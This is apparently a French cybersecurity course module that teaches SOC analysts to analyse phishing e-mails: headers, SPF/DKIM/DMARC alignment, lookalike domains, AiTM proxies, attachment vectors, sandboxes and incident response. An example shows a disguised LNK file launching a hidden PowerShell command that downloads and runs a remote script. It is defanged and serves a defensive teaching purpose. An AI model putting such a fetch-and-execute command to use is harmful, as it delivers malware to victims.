Le phishing reste la porte d'entrée la plus fréquente des attaques : vol d'identifiants, fraude au paiement, dépôt d'un premier malware. Pour un analyste SOC, c'est aussi la tâche la plus quotidienne : des utilisateurs signalent des messages suspects toute la journée. Ce module te donne une méthode pour analyser un e-mail **sans te mettre en danger**, trancher vite, et réagir à l'échelle de toute l'entreprise.

> [!IMPORTANT]
> Analyser un e-mail, c'est répondre à trois questions : **qui l'a vraiment envoyé** (en-têtes, authentification), **que veut-il faire faire** (lien, pièce jointe, virement), et **qui d'autre l'a reçu ou a cliqué** (étendue). On n'ouvre jamais un lien ou une pièce jointe depuis son poste.

## L'anatomie d'un e-mail

Un e-mail a deux couches qu'il ne faut jamais confondre : l'**enveloppe SMTP**, échangée entre serveurs, et les **en-têtes** que voit le destinataire.

| Élément | Où | Ce qu'il dit | Qui le contrôle |
|---|---|---|---|
| `MAIL FROM` / **Return-Path** | enveloppe | adresse de retour technique (rebonds) | l'expéditeur, vérifié par **SPF** |
| **From** | en-tête | l'adresse **affichée** au destinataire | l'expéditeur, protégé par **DMARC** |
| **Reply-To** | en-tête | où partent les réponses | l'expéditeur, **sans aucun contrôle** |
| **Received** | en-têtes | un par serveur traversé | chaque serveur ajoute le sien |
| **Authentication-Results** | en-tête | verdicts SPF, DKIM, DMARC | ton serveur de réception |
| **Message-ID** | en-tête | identifiant unique | le serveur d'envoi, utile pour retrouver les copies |

```text
Return-Path: <billing@micros0ft-support.com>
Received: from mail.micros0ft-support.com ([198.51.100.77])
        by mx.entreprise.fr with ESMTPS; Fri, 10 Oct 2026 08:14:22 +0200
Authentication-Results: mx.entreprise.fr;
       spf=pass smtp.mailfrom=micros0ft-support.com;
       dkim=none;
       dmarc=fail (p=REJECT) header.from=microsoft.com
From: "Microsoft 365" <no-reply@microsoft.com>
Reply-To: "Support facturation" <facturation.m365@gmail.com>
Subject: Action requise : votre abonnement sera suspendu sous 24 h
```

Lecture : SPF passe, mais pour le domaine **de l'attaquant** (`micros0ft-support.com`, avec un zéro). Le From affiche `microsoft.com`, qui n'est aligné avec rien : **DMARC échoue**. Les réponses partent vers Gmail. Trois signaux, un seul verdict : usurpation.

### Lire les en-têtes Received

Chaque serveur ajoute son en-tête **au-dessus** des précédents. On lit donc **du bas vers le haut** pour suivre le trajet depuis l'expéditeur. Attention : les en-têtes les plus bas peuvent être **forgés** par l'expéditeur ; seuls ceux ajoutés par des serveurs que tu connais (ton MX, ta passerelle) sont fiables.

## SPF, DKIM et DMARC en pratique

Le module Protocoles a posé les bases. En analyse, retiens surtout la notion d'**alignement** :

| Contrôle | Vérifie | Peut passer pour un domaine piégé ? |
|---|---|---|
| **SPF** | l'IP d'envoi est autorisée pour le domaine de l'**enveloppe** | oui : l'attaquant configure SPF pour son propre domaine |
| **DKIM** | le message est signé par le domaine indiqué dans la signature (`d=`) | oui : l'attaquant signe avec son propre domaine |
| **DMARC** | SPF ou DKIM passe **pour le domaine du From visible** | non, si le domaine usurpé publie `p=reject` ou `p=quarantine` |

> [!WARNING]
> « SPF pass » ne prouve **rien** sur la légitimité d'un message : cela dit seulement que le domaine de l'enveloppe autorise ce serveur. Et un message parfaitement authentifié peut venir d'une **boîte réellement compromise** chez un fournisseur. C'est le scénario de la fraude au paiement (BEC) : tous les contrôles passent, seul le Reply-To ou la demande inhabituelle trahit l'attaque.

## Repérer un domaine trompeur

| Technique | Exemple | Ce qui trompe |
|---|---|---|
| **Typosquatting** | `paypa1.com`, `micros0ft.com` | une faute de frappe ou un chiffre à la place d'une lettre |
| **Homoglyphe** | `pаypal.com` avec un « а » cyrillique, encodé `xn--…` (punycode) | caractères identiques à l'œil nu |
| **Domaine combiné** | `paypal-securite-compte.com` | le vrai nom, plus des mots rassurants |
| **Autre extension** | `entreprise.co` au lieu de `entreprise.com` | l'œil lit le nom, pas l'extension |
| **Sous-domaine trompeur** | `microsoft.com.connexion-securisee.net` | seul le domaine **de droite** compte |

La date de création d'un domaine (WHOIS) est un excellent indice : un domaine enregistré il y a trois jours qui imite ta banque n'a aucune raison d'être légitime.

## Analyser les liens sans danger

Les attaques actuelles visent surtout les **identifiants** : la pièce jointe a reculé au profit du lien vers une fausse page de connexion. Les pièges à connaître :

- **le texte affiché n'est pas la cible** : `<a href="https://piege.example">https://portail.entreprise.fr</a>` ;
- **les redirections** : raccourcisseurs, redirections ouvertes sur des sites légitimes, services d'hébergement connus (SharePoint, Google Docs) qui inspirent confiance ;
- **le QR code** (*quishing*) : le lien échappe aux filtres de la messagerie et s'ouvre sur un téléphone personnel, moins protégé ;
- **les proxys de phishing AiTM** (*adversary-in-the-middle*) : la page relaie en direct la vraie connexion Microsoft 365 ou Google, **MFA compris**, puis vole le cookie de session.

```mermaid
sequenceDiagram
    participant V as Victime
    participant P as Proxy de phishing
    participant M as Vrai portail Microsoft
    V->>P: identifiant + mot de passe
    P->>M: relaie la saisie
    M->>V: demande MFA (relayée)
    V->>P: code ou validation MFA
    P->>M: relaie
    M->>P: cookie de session
    Note over P: l'attaquant garde le cookie<br/>et ouvre la session sans MFA
```

Pour examiner un lien : on le **« défange »** dans les notes et les tickets (`hxxps://piege[.]example`) pour éviter tout clic accidentel, puis on le soumet à un service qui le visite à ta place (**urlscan.io**, sandbox), qui suit les redirections et capture la page.

> [!TIP]
> urlscan.io et VirusTotal rendent les résultats **visibles par d'autres** selon le mode choisi. Pour un lien qui contient un identifiant interne ou un jeton (lien de réinitialisation, document partagé), utilise le mode privé ou une sandbox interne.

## Les pièces jointes malveillantes

Depuis 2022, Microsoft bloque par défaut les **macros** des documents Office venus d'Internet, grâce au marquage **Mark of the Web** (MOTW). Les attaquants se sont adaptés :

| Vecteur | Principe | Pourquoi il marche |
|---|---|---|
| **ISO, IMG, VHD** | une image disque contenant la charge | les fichiers extraits échappaient au MOTW (corrigé fin 2022 pour ISO, d'autres conteneurs restent utilisés) |
| **LNK** | un raccourci qui lance une commande, souvent PowerShell | l'icône peut être celle d'un PDF, et Windows masque l'extension `.lnk` |
| **HTML smuggling** | un fichier HTML dont le JavaScript reconstruit la charge dans le navigateur | la passerelle ne voit qu'un fichier HTML |
| **Archive protégée par mot de passe** | ZIP ou 7z chiffré, mot de passe dans le corps du message | les filtres ne peuvent pas ouvrir l'archive |
| **OneNote, SVG, PDF avec lien** | supports moins surveillés | les règles se concentrent sur Office et les exécutables |

> [!EXAMPLE]
> `Facture_2026.pdf.lnk` dans un ZIP : l'utilisateur voit « Facture_2026.pdf » avec une icône Acrobat. Le double-clic lance `powershell -w hidden -c iwr hxxps://…/a.ps1 | iex`, qui télécharge et exécute la suite. Côté journaux, on retrouve `explorer.exe → powershell.exe` dans Sysmon 1, puis une connexion (Sysmon 3) et une requête DNS (Sysmon 22).

## Les sandboxes et la réputation

| Outil | Usage |
|---|---|
| **VirusTotal** | réputation d'un hash, d'une URL, d'un domaine ou d'une IP |
| **urlscan.io** | visite et capture d'une URL, redirections, ressources chargées |
| **ANY.RUN**, **Joe Sandbox**, **Hybrid Analysis**, **Triage** | exécution d'un fichier dans une VM et observation du comportement |
| Sandbox de la messagerie ou de l'EDR | analyse automatique, souvent privée |

Deux règles d'hygiène :

1. **Chercher le hash avant d'envoyer le fichier.** Un fichier soumis à VirusTotal est partagé avec ses abonnés : un document interne fuit, et un attaquant qui surveille son échantillon apprend qu'il est repéré.
2. **Une sandbox muette n'est pas un verdict.** Beaucoup de malwares détectent la machine virtuelle, attendent plusieurs minutes, exigent un clic ou une langue système précise. On prolonge, on change d'environnement, on complète par l'analyse statique.

## La démarche complète

```mermaid
flowchart TB
    A["Signalement ou alerte"] --> B["Récupérer le message original<br/>(.eml ou .msg, avec les en-têtes)"]
    B --> C["Expéditeur réel<br/>Return-Path, Received, Reply-To"]
    C --> D["SPF, DKIM, DMARC<br/>et alignement"]
    D --> E["Liens et pièces jointes<br/>hash, urlscan, sandbox"]
    E --> F{"Malveillant ?"}
    F -->|"non"| G["Réponse à l'utilisateur<br/>et clôture"]
    F -->|"oui"| H["Qui l'a reçu ?<br/>Qui a cliqué ou saisi ?"]
    H --> I["Purge, blocages,<br/>réinitialisation et<br/>révocation des sessions"]
```

## Réagir à l'échelle de l'entreprise

Un e-mail de phishing est rarement envoyé à une seule personne. Une fois le message jugé malveillant :

| Action | Comment |
|---|---|
| **Trouver toutes les copies** | recherche par expéditeur, objet, Message-ID ou URL (Microsoft Defender / Purview, outils d'investigation de Google Workspace) |
| **Purger** | suppression des messages dans toutes les boîtes |
| **Bloquer** | domaine et adresse d'envoi, URL au proxy, hash dans l'EDR |
| **Traiter les victimes** | qui a cliqué (journaux proxy), qui a saisi son mot de passe (connexions suspectes) : **réinitialisation et révocation des sessions** |
| **Chercher la persistance** | règles de boîte créées par l'attaquant (transfert vers l'extérieur, suppression automatique), applications OAuth autorisées |
| **Informer** | réponse à l'utilisateur qui a signalé, message de vigilance si la campagne est large, signalement à l'hébergeur ou au registraire |

> [!WARNING]
> Après un phishing AiTM, **changer le mot de passe ne suffit pas** : l'attaquant détient un cookie de session valide. Il faut révoquer toutes les sessions et les jetons de l'utilisateur, puis vérifier les connexions récentes et les règles de la boîte.

Le lab [En-têtes d'un e-mail de phishing](/labs/lab-phishing-headers) reprend l'exemple de ce module : tu y retrouves l'expéditeur réel, l'adresse de réponse et les indices d'usurpation.

## À retenir

- **Return-Path** (enveloppe, vérifié par SPF), **From** (affiché, protégé par DMARC), **Reply-To** (jamais contrôlé).
- Les en-têtes **Received** se lisent **du bas vers le haut** ; les plus bas peuvent être forgés.
- SPF ou DKIM peuvent passer pour le domaine de l'attaquant : seul **l'alignement DMARC** protège le From visible. Une boîte compromise passe tous les contrôles.
- Domaines trompeurs : faute de frappe, homoglyphe (`xn--`), domaine combiné, autre extension ; vérifier la date de création.
- On **défange** les URL et on les analyse à distance (urlscan, sandbox), jamais depuis son poste.
- Depuis le blocage des macros : ISO et autres conteneurs, **LNK**, HTML smuggling, archives chiffrées, liens AiTM.
- Hash d'abord, sandbox ensuite ; une sandbox muette n'est pas un verdict.
- Réponse : trouver toutes les copies, purger, bloquer, réinitialiser **et révoquer les sessions**, vérifier les règles de boîte.
